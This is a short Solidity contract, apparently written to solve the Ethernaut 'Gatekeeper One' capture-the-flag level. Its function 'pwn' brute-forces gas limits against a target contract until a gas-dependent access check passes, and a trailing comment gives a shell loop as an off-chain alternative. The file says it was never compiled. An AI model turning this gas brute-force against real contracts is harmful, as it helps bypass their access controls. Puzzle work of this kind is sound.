// SPDX-License-Identifier: MIT
// Find the gas value that satisfies `gasleft() % N == 0` (Ethernaut Gatekeeper One) or an 'undergassing' window.
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

contract GasBrute {
    event Found(uint256 gas);

    // data = abi.encodeWithSignature("enter(bytes8)", key);  base ~ 8191 * 3
    function pwn(address t, bytes calldata data, uint256 base, uint256 span) external returns (uint256) {
        for (uint256 i = 0; i < span; i++) {
            (bool ok,) = t.call{gas: base + i}(data);
            if (ok) {
                emit Found(base + i);
                return base + i;
            }
        }
        revert("no gas value worked");
    }
}
// Off-chain alternative (works on a fork): for g in $(seq 100000 100 400000); do cast call ... --gas-limit $g && echo $g; done
